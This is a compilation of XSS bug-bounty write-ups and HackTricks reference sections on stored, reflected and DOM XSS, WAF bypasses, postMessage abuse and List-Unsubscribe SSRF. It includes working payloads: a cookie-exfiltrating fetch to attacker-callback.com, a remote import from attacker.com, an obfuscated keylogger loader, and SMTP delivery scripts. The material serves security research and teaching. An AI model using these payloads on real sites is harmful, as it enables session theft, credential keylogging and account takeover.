# XSS — Techniques

157 step-by-step write-ups.

## From Stored XSS to Forced Login via Cookie Tossing

**Target:** app.target.com / courses.target.com (anonymised bug bounty target; S3-backed CDN on public.cdn.target.com)

**Severity/Bounty:** P2

1. Uploaded a crafted SVG through the profile-picture upload on app.target.com, intercepted in Burp; the app wrote it to Amazon S3 via presigned URLs with no content sanitisation and no Content-Type check.
2. Opened the uploaded file on public.cdn.target.com: it downloaded instead of rendering because the response carried Content-Disposition: attachment.
3. Intercepted that response in Burp, changed the header to Content-Disposition: inline, forwarded it, and reloaded the file; the SVG rendered and the script executed.
4. Tried session-cookie theft on app.target.com (cookies were HttpOnly), CORS abuse and postMessage gadgets, all of which failed.
5. Pivoted to cookie tossing on courses.target.com, a WordPress instance that sets wordpress_logged_in_hash and wordpress_sec_hash.
6. Uploaded an SVG that runs document.cookie = "wordpress_logged_in_hash=attackers-cookie; Domain=.target.com; path=/" and document.cookie = "wordpress_sec_hash=attackers-cookie; Domain=.target.com; path=/wp-admin/".
7. Opened the CDN link as the victim in a second browser; the victim was logged into the attacker's WordPress account (session fixation), reported as P2.
Root cause: an attacker-controlled SVG served from a sibling subdomain executed JavaScript that could write Domain=.target.com cookies and overwrite the WordPress session cookies.

> Source: https://medium.com/@vicodo/from-stored-xss-to-forced-login-via-cookie-tossing-054495acbf91

---

## The Renderer That Trusted Its Own Output: Stored XSS Through a Markdown Sanitization Gap

**Target:** Fernglen Docs (collaborative documentation platform, bug bounty program)

1. Submitted literal <script> tags inside Markdown source; they were stripped, confirming an input-side filter and a second post-conversion sanitization pass.
2. Tried ![alt text](nonexistent-image.jpg "title" onerror="alert(document.cookie)") and the attempted attribute injection was escaped as literal text in the title field.
3. Sent Markdown raw inline HTML containing <details><summary>Click to expand</summary><svg onload="fetch('https://attacker-callback.com/c?d='+document.cookie)"></svg></details> and the <svg> plus its onload attribute survived into the rendered HTML.
4. Published the document and loaded it in a browser; the onload fired on render and the callback server received an outbound request carrying the viewer's session cookie.
5. Opened the published document while logged in as a second, self-controlled test account and confirmed the callback arrived with that account's genuine cookie value.
6. Deleted the test document after capturing evidence, then reported; the platform patched the sanitizer to strip event-handler attributes across all allowed elements and added regression tests.

Root cause: the post-conversion HTML sanitizer allowed the <svg> tag through its allowlist but did not strip event-handler attributes from permitted elements, so Markdown's raw inline HTML passthrough delivered executable script.

> Source: https://medium.com/@t4nv1/the-renderer-that-trusted-its-own-output-stored-xss-through-a-markdown-sanitization-gap-ab5dc640e5f7

---

## Killed by a Browser, Revived by a Backslash

**Target:** NASA (Bugcrowd VDP) — nasa.gov spacecraft time-series search platform

**Severity/Bounty:** P4 as triaged, researcher requested review

1. Enumerated ~2,800 live NASA web apps during recon and revisited an already-tested domain that hosts a search/plot/download tool for spacecraft time-series data.
2. Walked its 3-stage flow (eval1 topic, eval2 dataset, eval3 preload) and found the preload request — POST body or GET query parameters — reflected inside a JavaScript function call.
3. Replayed the preload request in Burp with a single quote `'` in the parameter and confirmed it broke out of the JS string.
4. Hit the browser-encoding blocker: a normal browser URL-encodes the quote so the reflected value stays encoded; a POST with `Content-Type: text/plain` was rejected because the cgi-lib backend was not configured for it.
5. Probed the WAF: `document.domain` passed but `cookie`, `location`, backticks, `${}`, space, `+`, `=`, `[]`, `!` and HTML-like tags were blocked.
6. Built keyword bypasses: `Reflect.get(window,unescape('%6c%6f%63%61%74%69%6f%6e')).assign('https://ATTACKER/')` for window.location, `atob('Y29va2ll')` for document.cookie, and `String.fromCodePoint(60,104,50,62,...)` via `insertAdjacentHTML('afterbegin', ...)` for HTML injection.
7. Used `\x27` in place of `'` so the server decodes it to a quote while the browser transmits it unencoded, making the payload fire in a normal browser.
8. Reported reflected XSS plus the WAF bypass and a working phishing PoC under the nasa.gov certificate to NASA's Bugcrowd VDP; it was rated P4.
Root cause: Query/body parameter reflected unescaped into a JavaScript string in the preload endpoint, with only a keyword-matching WAF in front.

> Source: https://medium.com/@cfmohammed24/killed-by-a-browser-revived-by-a-backslash-8baa64c30b28

---

## Bypass the Bypass (XSS)

**Target:** forms.palestine.com (VDP)

1. Discovered an unescaped reflection inside an inline script block at https://forms.palestine.com/dummy.aspx?nav=... where input was placed inside a JavaScript function call: loadTRLCollection('INPUT', 'TRLcontent').
2. Bypassed the initial function signature requirement and parentheses filter using backtick template strings and operator concatenation: ?nav=HERE', 'TRLcontent')-alert;//.
3. When the vendor blocklisted '-' and backticks in a partial patch without escaping quotes, bypassed the fix by injecting a raw newline: ?nav=HERE','TRLcontent')%0Aalert(document.domain)%0A//.
Root cause: User input was reflected directly into an inline JavaScript function call context without contextual JavaScript encoding.

> Source: https://medium.com/@belalmohamed3690/bypass-the-bypass-xss-53c8d55a8fa8

---

## Stored XSS in an Admin Alert Component via an Admin-Editable Store Name

**Target:** Ruby on Rails E-Commerce Platform

1. Authenticated as a lower-privilege admin entitled to modify store metadata and set the store name to an XSS payload: <img src=x onerror=alert(document.domain)>.
2. Triggered a bulk store deletion operation that failed on the crafted store, triggering a flash alert notification in the admin interface.
3. Observed the alert component construct its flash notification message using a non-_html I18n translation key joined with raw <br/> and explicitly marked with .html_safe.
4. When a higher-privileged admin viewed the dashboard, the unescaped store name payload executed arbitrary JavaScript in the admin context.
Root cause: The Rails flash notification component bypassed standard Rails HTML escaping by calling .html_safe on an interpolated string containing an admin-controlled store name.

> Source: https://medium.com/@zyadatef2462003/stored-xss-in-an-admin-alert-component-via-an-admin-editable-store-name-2bbc910e2fe4

---

## How I Turned a Language Parameter Into DOM-Based XSS Across Multiple Affiliate Portals

**Target:** Production Affiliate Marketing Platform

1. Identified a lang query parameter on login and affiliate landing pages (e.g. ?lang=en) that was read directly by client-side JavaScript.
2. Observed the front-end pass the unvalidated parameter string into an outdated jQuery library (v1.11.1) selector/DOM construction sink.
3. Injected an HTML breakout payload into the lang parameter: ?lang=en"><img src=x onerror=alert(document.domain)>.
4. Confirmed that jQuery parsed the string as HTML elements, executing JavaScript within the victim's browser session under the affiliate portal's origin.
Root cause: The client-side language selector extracted query parameters from window.location and passed them unencoded into unsafe jQuery HTML parsing sinks.

> Source: https://medium.com/@redhunter01/how-i-turned-a-language-parameter-into-dom-based-xss-across-multiple-affiliate-portals-9111364b7678

---

## No Click, No Login: A Reflected DOM XSS in a Documentation Search Box

**Target:** Enterprise Documentation Portal

1. Discovered an unauthenticated documentation search interface that reflected unmatched search queries from the ?q= URL parameter directly into the DOM using innerHTML.
2. Identified that standard event handlers (e.g. onerror, onload) were blocked by an edge WAF and query strings were tokenized by the search indexer.
3. Crafted a payload leveraging CSS content visibility and the rarely-filtered oncontentvisibilityautostatechange event combined with dynamic import(): ?q=<del style="content-visibility:auto" oncontentvisibilityautostatechange="import('//attacker.com/x.js')">.
4. Confirmed that the event fired automatically upon page rendering without requiring any user click, hover, or interaction in the origin sharing login session cookies.
Root cause: Unsanitized search query terms were written directly into the DOM via innerHTML while edge WAF rules relied on incomplete event handler blocklists.

> Source: https://medium.com/@0xforgetmenot/no-click-no-login-a-reflected-dom-xss-in-a-documentation-search-box-c4471365af49

---

## From CSPT to DOM XSS — Chaining an Open Redirect with Malicious JSON

**Target:** Undisclosed web application (bug bounty)

1. Identify profile page that reads "id" from URL query param and uses it directly in fetch(`/api/user/${id}`).
2. Supply a path traversal value as the id: ../../redirect?url=https://attacker.example/profile.json — produces fetch URL /api/user/../../redirect?url=...
3. Server normalizes the path, resolving it to /redirect?url=... — the open redirect forwards the fetch to attacker-controlled server.
4. Host a malicious JSON file at attacker.example/profile.json with an XSS payload in the array field that gets rendered via innerHTML: {"links":["<img src=x onerror=alert(1)>"]}
5. Application accepts the response as valid user data and inserts the malicious field into the DOM via innerHTML, executing XSS.
Root cause: Client-side path traversal via unsanitized URL parameter inserted directly into fetch path; chained with an open redirect to reach attacker-controlled JSON; DOM sink uses innerHTML without sanitization.

> Source: https://medium.com/@AstroKrypTech/from-cspt-to-dom-xss-chaining-an-open-redirect-with-malicious-json-71a58c462c2a

---

## CVE-2026-93485 Explained: How One WordPress Comment Can Hand Over the Server

**Target:** WordPress core (CVE-2026-93485)

**Severity/Bounty:** CVE

1. Post an anonymous comment containing: <blockquote cite="a\nb"><code>x" onfocus=alert(document.domain) autofocus tabindex=0</code></blockquote> (newline \n inside cite attribute).
2. KSES sanitizer passes blockquote[cite] as it's on the allowlist — malicious content stored.
3. On display, wpautop() processes the newline inside cite — a regex bug rewrites the attribute, breaking it out of the cite context and injecting the onfocus event handler into the blockquote element.
4. Page loads with the XSS auto-triggered (autofocus + onfocus = no click required).
5. When an administrator views the comment, the script borrows the admin's plugin-install privilege and chains to RCE by uploading a malicious plugin.
Root cause: Mismatch between KSES sanitizer (save-time) and wpautop()/wptexturize() output-time filter chain; \n inside a cite attribute value is interpreted differently by the two passes, allowing attribute injection that bypasses the initial sanitization.

> Source: https://medium.com/@guidancewhite/cve-2026-93485-explained-how-one-wordpress-comment-can-hand-over-the-server-e3e3725e7d88

---

## Reflected XSS on Jomart Marketplace (Government E-commerce Platform, Jombang)

**Target:** Jomart Marketplace — marketplace.jombangkab.go.id (official e-commerce of Jombang local government, Indonesia — responsible disclosure, confirmed fix)

**Severity/Bounty:** - (responsible disclosure)

1. Target the product search feature on the homepage — a classic reflected input point.
2. Submit special characters to check encoding: test"<> — response shows them unencoded, confirming no output encoding.
3. Test a basic XSS payload in the search parameter: <IMG """><SCRIPT>alert("XSS By ./ARN")</SCRIPT>"> — browser executes the alert.
4. Craft a malicious search URL and send to victims — any user clicking the link executes attacker JavaScript in their browser.
Root cause: Search query parameter reflected directly into the HTML response without output encoding or sanitization; " < > characters passed through untouched, allowing HTML/JS injection.

> Source: https://medium.com/@nirwasitaaran/menemukan-bug-xss-di-web-marketplace-jombang-efff23b3589a

---

## Cross-Origin postMessage DOM XSS — From a Missing Origin Check to Authenticated Account Compromise

**Target:** Undisclosed large consumer web application (bug bounty)

1. During JS recon, find a window.addEventListener("message", handler) associated with a third-party voting integration — no event.origin check.
2. The handler reads event.data.options.link and passes it to sanitize() then window.location.href — identify the sanitize() library (sanitize-html) and version.
3. Test the sanitizer locally to find a bypass: supply a javascript: URI variant the specific version allows, or a data: URI that reaches execution via window.location.href.
4. Build an attacker-controlled iframe/page that postMessage()s the malicious link payload: window.postMessage({action:"redirect", options:{link:"javascript:..."}}, "*").
5. When victim's page receives the message, location.href is set to the payload — JS executes in the victim's authenticated context, enabling account actions.
Root cause: postMessage handler did not validate event.origin, trusting messages from any origin; attacker-controlled value flowed through a misconfigured sanitizer into window.location.href (a DOM-based XSS sink); combined with authenticated context it escalated to account compromise.

> Source: https://medium.com/@redhunter01/cross-origin-postmessage-dom-xss-from-a-missing-origin-check-to-authenticated-account-compromise-759589196176

---

## XSS in PDF Upload — Embedded JavaScript Executes When Owner Views Onboarding Docs

**Target:** Undisclosed SaaS application (private bug bounty / security engagement)

1. During JS bundle analysis, discover the application uses a PDF rendering library with a known CVE that executes embedded JavaScript when rendering PDFs in-browser (rather than downloading).
2. Identify the "onboarding docs" upload flow: invited employees (lowest privilege) are required to upload documents that the owner (highest privilege) then views in-app.
3. Use a public PoC Python script to embed a JS payload (e.g., cookie stealer, session hijacker) into a weaponized PDF.
4. Upload the weaponized PDF through the onboarding docs flow as a low-privilege invited user.
5. Switch to the owner account — opening the PDF in the in-app viewer executes the embedded JavaScript in the owner's session context.
Root cause: Application rendered PDFs in-browser using a vulnerable library that executed embedded JavaScript; no sanitization of PDF content before rendering; the upload flow allowed lowest-privilege users to place malicious files in a path that high-privilege users would view.

> Source: https://medium.com/@belalmohamed3690/xss-in-pdf-upload-d0e795c161f5

---

## Reflected XSS in a Public Event Waitlist Application

**Target:** Undisclosed public-facing event waitlist application (security assessment)

1. Identify /event-waitlist?event=<EVENT>&lang=<LANGUAGE> — replace lang value with TEST123, confirm reflection in server response.
2. Inspect where the value is reflected: inside an HTML attribute — <input type="hidden" name="lang" value="USER_INPUT"> — no output encoding applied.
3. Terminate the attribute with a double-quote and inject an event handler: lang=en" onmouseover="alert(1) — or lang=en"><img src=x onerror=alert(1)>
4. Confirm JS executes in the browser under the application's origin.
5. Craft a malicious URL and deliver to victims — executes attacker JS in their browser with no user interaction beyond clicking the link.
Root cause: Language selection parameter reflected inside an HTML attribute context without contextual output encoding; attribute could be terminated with a double-quote character, enabling arbitrary HTML/event handler injection.

> Source: https://medium.com/@redhunter01/reflected-xss-in-a-public-event-waitlist-application-d1ef92f10e21

---

## Real-World XSS Escalation — From XSS to Admin Account Creation via CSRF Token Extraction

**Target:** Undisclosed application with admin functionality (bug bounty research)

1. Identify a stored or reflected XSS that executes in the application's origin.
2. From the XSS context, make a same-origin XHR to the admin account-creation page: GET /user/new.
3. Parse the response HTML to extract the CSRF token from a meta tag: page.getElementsByName("csrf-token")[0].getAttribute("content").
4. Submit a POST request to create a new admin account using the extracted CSRF token and the victim's authenticated session.
5. New admin account created — attacker logs in with the freshly created admin credentials.
Root cause: XSS provided same-origin script execution; CSRF token was readable via same-origin XHR from the account creation page; combining both allowed the attacker to forge authenticated admin account creation requests — escalating XSS impact from session theft to persistent admin access creation.

> Source: https://medium.com/@viodex02/real-world-xss-escalation-impact-1c5f5e17240e

---

## Practical Source-to-Sink Verification

**Target:** N/A (reference: HACKTRICKS)

A useful audit follows attacker-controlled data across URL parameters, storage, DOM reads, and extension messages, then separately proves that the destination page is externally reachable. Recent extension-security research highlights URL-fed web-accessible pages, external messages, and unsafe data copied from websites as distinct entry paths.

```bash
# Review the security-relevant manifest surface without assuming MV2/MV3 syntax
jq '{manifest_version, content_security_policy, sandbox,
     web_accessible_resources, externally_connectable,
     permissions, host_permissions}' manifest.json

# Triage common attacker sources, HTML/code sinks, bridges, and privileged execution
rg -n --glob '*.{js,html}' \
  'URLSearchParams|location\.(search|hash)|innerHTML|outerHTML|insertAdjacentHTML|\.html\(|document\.write|eval\(|new Function|set(Time|Inter)val|executeScript|postMessage|onMessage'
```

Then validate each candidate in the unpacked extension:

1. Map the exact chain, for example `location.search -> URLSearchParams -> .html()`, and note any decoding, templating, or sanitization between source and sink.
2. Check the relevant MV3 `web_accessible_resources[].matches` or `extension_ids`, not merely the resource path. If `use_dynamic_url` is enabled, obtain the runtime URL from the extension rather than hard-coding the installed ID.
3. Start with a non-script marker such as `probe` to prove HTML interpretation. Next use a context-appropriate execution probe and inspect DevTools for CSP violations.
4. If markup is inserted but every execution path is blocked, report **HTML injection**, not XSS. Continue looking for privileged event handlers, attacker-controlled navigation, DOM clobbering, or a message bridge instead of claiming that an inline handler bypasses CSP.
5. After code execution, enumerate the APIs available in that exact context and trace `runtime.sendMessage`, `runtime.connect`, and `postMessage` consumers. The impact comes from reachable privileged operations, not from the extension origin alone.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Inside HTML tags attribute

**Target:** N/A (reference: HACKTRICKS)

If your input is reflected inside the value of the attribute of a tag you could try:

1. To **escape from the attribute and from the tag** (then you will be in the raw HTML) and create new HTML tag to abuse: `"><img [...]`
2. If you **can escape from the attribute but not from the tag** (`>` is encoded or deleted), depending on the tag you could **create an event** that executes JS code: `" autofocus onfocus=alert(1) x="`
3. If you **cannot escape from the attribute** (`"` is being encoded or deleted), then depending on **which attribute** your value is being reflected in **if you control all the value or just a part** you will be able to abuse it. For **example**, if you control an event like `onclick=` you will be able to make it execute arbitrary code when it's clicked. Another interesting **example** is the attribute `href`, where you can use the `javascript:` protocol to execute arbitrary code: **`href="javascript:alert(1)"`**
4. If your input is reflected inside "**unexpoitable tags**" you could try the **`accesskey`** trick to abuse the vuln (you will need some kind of social engineer to exploit this): **`" accesskey="x" onclick="alert(1)" x="`**
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Attribute-only login XSS behind WAFs

**Target:** N/A (reference: HACKTRICKS)

A corporate SSO login page reflected the OAuth `service` parameter inside the `href` attribute of `<a id="forgot_btn" ...>`. Even though `<` and `>` were HTML-encoded, double quotes were not, so the attacker could close the attribute and reuse the same element to inject handlers such as `" onfocus="payload" x="`.

1. **Inject the handler:** Simple payloads like `onclick="print(1)"` were blocked, but the WAF only inspected the first JavaScript statement in inline attributes. Prefixing a harmless expression wrapped in parentheses, then a semicolon, allowed the real payload to execute: `onfocus="(history.length);malicious_code_here"`.
2. **Auto-trigger it:** Browsers focus any element whose `id` matches the fragment, so appending `#forgot_btn` to the exploit URL forces the anchor to focus on page load and runs the handler without requiring a click.
3. **Keep the inline stub tiny:** The target already shipped jQuery. The handler only needed to bootstrap a request via `$.getScript(...)` while the full keylogger lived on the attacker's server.

**Building strings without quotes**

Single quotes were returned URL-encoded and escaped double quotes corrupted the attribute, so the payload generated every string with `String.fromCharCode`. A helper function makes it easy to convert any URL into char codes before pasting it into the attribute:

```javascript
function toCharCodes(str){
  return `const url = String.fromCharCode(${[...str].map(c => c.charCodeAt(0)).join(',')});`
}
console.log(toCharCodes('https://attacker.tld/keylogger.js'))
```

A resulting attribute looked like:

```html
onfocus="(history.length);const url=String.fromCharCode(104,116,116,112,115,58,47,47,97,116,116,97,99,107,101,114,46,116,108,100,47,107,101,121,108,111,103,103,101,114,46,106,115);$.getScript(url),function(){}"
```

**Why this steals credentials**

The external script (loaded from an attacker-controlled host or Burp Collaborator) hooked `document.onkeypress`, buffered keystrokes, and every second issued `new Image().src = collaborator_url + keys`. Because the XSS only fires for unauthenticated users, the sensitive action is the login form itself—the attacker keylogs usernames and passwords even if the victim never presses "Login".

Weird example of Angular executing XSS if you controls a class name:

```html

  aaa

```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## XSS (Cross Site Scripting) — Methodology

**Target:** N/A (reference: HACKTRICKS)

1. Check if **any value you control** (_parameters_, _path_, _headers_?, _cookies_?) is being **reflected** in the HTML or **used** by **JS** code.
2. **Find the context** where it's reflected/used.
3. If **reflected**
   1. Check **which symbols can you use** and depending on that, prepare the payload:
      1. In **raw HTML**:
         1. Can you create new HTML tags?
         2. Can you use events or attributes supporting `javascript:` protocol?
         3. Can you bypass protections?
         4. Is the HTML content being interpreted by any client side JS engine (_AngularJS_, _VueJS_, _Mavo_...), you could abuse a [**Client Side Template Injection**](../client-side-template-injection-csti.md).
         5. If you cannot create HTML tags that execute JS code, could you abuse a [**Dangling Markup - HTML scriptless injection**](../dangling-markup-html-scriptless-injection/index.html)?
      2. Inside a **HTML tag**:
         1. Can you exit to raw HTML context?
         2. Can you create new events/attributes to execute JS code?
         3. Does the attribute where you are trapped support JS execution?
         4. Can you bypass protections?
      3. Inside **JavaScript code**:
         1. Can you escape the `<script>` tag?
         2. Can you escape the string and execute different JS code?
         3. Are your input in template literals \`\`?
         4. Can you bypass protections?
      4. Javascript **function** being **executed**
         1. You can indicate the name of the function to execute. e.g.: `?callback=alert(1)`
4. If **used**:
   1. You could exploit a **DOM XSS**, pay attention how your input is controlled and if your **controlled input is used by any sink.**

When working on a complex XSS you might find interesting to know about:
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Server-side unsubscribe proxies -> SSRF

**Target:** N/A (reference: HACKTRICKS)

Some clients, such as the Nextcloud Mail app, proxy the unsubscribe action server-side: clicking the button instructs the server to fetch the supplied URL itself. That turns the header into an SSRF primitive, especially when administrators set `'allow_local_remote_servers' => true` (documented in [HackerOne report 2902856](https://hackerone.com/reports/2902856)), which allows requests toward loopback and RFC1918 ranges.

1. **Craft an email** where `List-Unsubscribe` targets an attacker-controlled endpoint (for blind SSRF use Burp Collaborator / OAST).
2. **Keep `List-Unsubscribe-Post: List-Unsubscribe=One-Click`** so the UI shows a single-click unsubscribe button.
3. **Satisfy trust requirements**: Nextcloud, for example, only performs HTTPS unsubscribe requests when the message passes DKIM, so the attacker must sign the email using a domain they control.
4. **Deliver the message to a mailbox processed by the target server** and wait until a user clicks the unsubscribe button.
5. **Observe the server-side callback** at the collaborator endpoint, then pivot to internal addresses once the primitive is confirmed.

```text
List-Unsubscribe: <http://abcdef.oastify.com>
List-Unsubscribe-Post: List-Unsubscribe=One-Click
```

DKIM-signed List-Unsubscribe message for SSRF testing

```python
#!/usr/bin/env python3
import smtplib
from email.message import EmailMessage
import dkim

smtp_server = "mail.example.org"
smtp_port = 587
smtp_user = "user@example.org"
smtp_password = "REDACTED"
dkim_selector = "default"
dkim_domain = "example.org"
dkim_private_key = """-----BEGIN PRIVATE KEY-----\n...\n-----END PRIVATE KEY-----"""

msg = EmailMessage()
msg.set_content("One-click unsubscribe test")
msg["From"] = "list@example.org"
msg["To"] = "victim@example.org"
msg["Subject"] = "Mailing list"
msg["List-Unsubscribe"] = "<http://abcdef.oastify.com>"
msg["List-Unsubscribe-Post"] = "List-Unsubscribe=One-Click"

raw = msg.as_bytes()
signature = dkim.sign(
    message=raw,
    selector=dkim_selector.encode(),
    domain=dkim_domain.encode(),
    privkey=dkim_private_key.encode(),
    include_headers=["From", "To", "Subject"]
)
msg["DKIM-Signature"] = signature.decode().split(": ", 1)[1].replace("\r", "").replace("\n", "")

with smtplib.SMTP(smtp_server, smtp_port) as smtp:
    smtp.starttls()
    smtp.login(smtp_user, smtp_password)
    smtp.send_message(msg)
```

**Testing notes**

- Use an OAST endpoint to collect blind SSRF hits, then adapt the `List-Unsubscribe` URL to target `http://127.0.0.1:PORT`, metadata services, or other internal hosts once the primitive is confirmed.
- Because the unsubscribe helper often reuses the same HTTP stack as the application, you inherit its proxy settings, HTTP verbs, and header rewrites, enabling further traversal tricks described in the [SSRF methodology](../ssrf-server-side-request-forgery/README.md).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Stored XSS via `javascript:` URIs

**Target:** N/A (reference: HACKTRICKS)

1. **Send yourself an email** where the header points to a `javascript:` URI while keeping the rest of the message benign so that spam filters do not drop it.
2. **Ensure the UI renders the value** (many clients show it in a "List Info" pane) and check whether the resulting `<a>` tag inherits attacker-controlled attributes such as `href` or `target`.
3. **Trigger execution** (e.g., CTRL+click, middle-click, or "open in new tab") when the link uses `target="_blank"`; browsers will evaluate the supplied JavaScript in the origin of the webmail application.
4. Observe the stored-XSS primitive: the payload persists with the email and only requires a click to execute.

```text
List-Unsubscribe: <javascript://attacker.tld/%0aconfirm(document.domain)>
List-Unsubscribe-Post: List-Unsubscribe=One-Click
```

The newline byte (`%0a`) in the URI shows that even unusual characters survive the rendering pipeline in vulnerable clients such as Horde IMP H5, which will output the string verbatim inside the anchor tag.

Minimal SMTP PoC that delivers a malicious List-Unsubscribe header

```python
#!/usr/bin/env python3
import smtplib
from email.message import EmailMessage

smtp_server = "mail.example.org"
smtp_port = 587
smtp_user = "user@example.org"
smtp_password = "REDACTED"
sender = "list@example.org"
recipient = "victim@example.org"

msg = EmailMessage()
msg.set_content("Testing List-Unsubscribe rendering")
msg["From"] = sender
msg["To"] = recipient
msg["Subject"] = "Newsletter"
msg["List-Unsubscribe"] = "<javascript://evil.tld/%0aconfirm(document.domain)>"
msg["List-Unsubscribe-Post"] = "List-Unsubscribe=One-Click"

with smtplib.SMTP(smtp_server, smtp_port) as smtp:
    smtp.starttls()
    smtp.login(smtp_user, smtp_password)
    smtp.send_message(msg)
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Hunting checklist

**Target:** N/A (reference: HACKTRICKS)

When testing this technique in the wild, look for the following combination:

1. A way to make the victim cache **attacker-influenced bytes** under a stable URL.
2. A second code path where the **same URL** is later treated as a **document/navigation target**.
3. A reliable way to **disable or evict bfcache**.
4. A final rendering/execution gadget (HTML injection, CSP bypass, JSONP, content-type confusion, alternate response modes, etc.).

Good targets are APIs or debug endpoints that can be reached through one flow but later revisited as a top-level navigation or iframe navigation.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Reproducing the behavior

**Target:** N/A (reference: HACKTRICKS)

1. Visit a webpage, e.g. `https://example.com`.
2. Execute `open("http://spanote.seccon.games:3000/api/token")`, which returns a `500` response.
3. In the newly opened tab, navigate to `http://spanote.seccon.games:3000/`. This causes the response of `http://spanote.seccon.games:3000/api/token` to be kept in **disk cache**.
4. Trigger `history.back()` in the popup/tab.
5. Because bfcache is disabled by the opener relationship, Chrome restores the previous response from **disk cache**, rendering the cached JSON response in the page.

You can confirm the behavior using:

- **Network** panel entries marked as served **from disk cache**.
- **Application --> Back/forward cache** in DevTools.
- Chrome's **notRestoredReasons** tooling, which exposes reasons such as `related-active-contents`.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Overrides

**Target:** N/A (reference: HACKTRICKS)

Chrome DevTools Local Overrides stores a local replacement for a network resource and serves that replacement on subsequent page loads.

1. Open **DevTools > Sources > Overrides**.
2. Select an empty local folder and allow DevTools to access it.
3. In the **Page** tree, right-click the target script and select **Override content** or **Save for overrides**, depending on the Chrome version.
4. Add `debugger;`, save the file, and reload the page.

.png>)

The saved local copy now replaces the matching network resource while overrides are enabled. Changes therefore persist across reloads, but they affect only your local browser profile.

.png>)

The XSS challenge walkthrough in reference 3 demonstrates this `debugger;` and Local Overrides workflow during a practical client-side analysis.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Chaining note: converting self-XSS into higher-impact XSS

**Target:** N/A (reference: HACKTRICKS)

If the HTML injection is only rendered inside the attacker's own storage bucket (profile, draft, testimonial list, etc.), DOM clobbering may initially look like self-XSS. Check whether predictable session cookies, IDOR/BOLA, shared objects, or authorization flaws let you:

1. **Store** the payload in another user's scope.
2. **Render** that same stored payload while authenticated as the victim/admin.

This is especially relevant when the sink is only reached after loading user-specific content.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Why this is frequently exploitable

**Target:** N/A (reference: HACKTRICKS)

1. The app treats `window.someConfig || {}` as trusted.
2. Duplicate IDs produce an `HTMLCollection` instead of a single node.
3. `name` attributes become object-like properties on that collection.
4. URL-valued sinks (`script.src`, `iframe.src`, `fetch()`, redirects, etc.) coerce DOM nodes to strings.
5. If CSP allows the target origin, or no restrictive `script-src` exists, attacker JS executes.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Settings Overview (2025)

**Target:** N/A (reference: HACKTRICKS)

DOM Invader is now split into **Main / Attack Types / Misc / Canary** categories.

1. **Main**
   * **Enable DOM Invader** – global switch.
   * **Postmessage interception** – turn on/off message logging; sub-toggles for auto-mutation.
   * **Custom Sources/Sinks** – *cog icon* ➜ enable/disable specific sinks (e.g. `eval`, `setAttribute`) that may break the app. 

2. **Attack Types**
   * **Prototype pollution** (with per-technique settings).
   * **DOM clobbering**.

3. **Misc**
   * **Redirect prevention** – block client-side redirects so the sink list isn’t lost.
   * **Breakpoint before redirect** – pause JS just before redirect for call-stack inspection.
   * **Inject canary into all sources** – auto-inject canary everywhere; configurable source/parameter allow-list.

4. **Canary**
   * View / randomize / set custom canary; copy to clipboard. Changes require browser reload.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## DOM Invader

**Target:** N/A (reference: HACKTRICKS)

DOM Invader is a browser tool installed in **Burp Suite's built-in Chromium browser**. It assists in **detecting DOM XSS and other client-side vulnerabilities** (prototype pollution, DOM clobbering, etc.) by automatically **instrumenting JavaScript sources and sinks**. The extension ships with Burp and only needs to be enabled.

DOM Invader adds a tab to the browser’s DevTools panel that lets you:

1. **Identify controllable sinks** in real time, including context (attribute, HTML, URL, JS) and applied sanitization.
2. **Log, edit and resend `postMessage()` web-messages**, or let the extension mutate them automatically.
3. **Detect client-side prototype-pollution sources and scan for gadget→sink chains**, generating PoCs on-the-fly.
4. **Find DOM clobbering vectors** (e.g. `id` / `name` collisions that overwrite global variables).
5. **Fine-tune behaviour** via a rich Settings UI (custom canary, auto-injection, redirect blocking, source/sink lists, etc.).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Enable it

**Target:** N/A (reference: HACKTRICKS)

<figure><img src="../../images/image (1129).png" alt=""><figcaption></figcaption></figure>

1. Open **Proxy ➜ Intercept ➜ Open Browser** (Burp’s embedded browser).
2. Click the **Burp Suite** logo (top-right). If it’s hidden, click the jigsaw-piece first.
3. In **DOM Invader** tab, toggle **Enable DOM Invader** ON and press **Reload**.
4. Open DevTools ( `F12` / Right-click ➜ Inspect ) and dock it. A new **DOM Invader** panel appears.

> Burp remembers the state per profile. Disable it under *Settings ➜ Tools ➜ Burp’s browser ➜ Store settings...* if required.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Prototype Pollution

**Target:** N/A (reference: HACKTRICKS)

Enable under **Settings ➜ Attack types ➜ Prototype pollution**.

Workflow:

1. **Browse** – DOM Invader flags pollution **sources** (`__proto__`, `constructor`, `prototype`) found in URL/query/hash or JSON web-messages.
2. **Test** – clicks *Test* to open a PoC tab where `Object.prototype.testproperty` should exist:

   ```javascript
   let obj = {};
   console.log(obj.testproperty); // ➜ 'DOM_INVADER_PP_POC'
   ```
3. **Scan for gadgets** – DOM Invader bruteforces property names and tracks whether any end up in dangerous sinks (e.g. `innerHTML`).
4. **Exploit** – when a gadget-sink chain is found an *Exploit* button appears that chains source + gadget + sink to trigger alert.

Advanced settings (cog icon):

* **Remove CSP / X-Frame-Options** to keep iframes workable during gadget scanning.
* **Scan techniques in separate frames** to avoid `__proto__` vs `constructor` interference.
* **Disable techniques** individually for fragile apps.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Markup injection to DOM gadgets

**Target:** N/A (reference: HACKTRICKS)

1. Enumerate DOM reads (`querySelector*`, `getElement*`, XPath, `event.target/currentTarget`) and trace their returned attributes, `dataset`, text, or URLs forward to the sinks listed above.
2. Inject a node matching the exact selector and inspect the **live DOM**, not just the response/source view. Check which node `document.querySelector(...)` returns at the moment the gadget runs.
3. If a legitimate match wins, try an earlier injection point, root-element attribute merging, or table foster parenting. Also test duplicate IDs/names because selector order and collection indexing may matter.
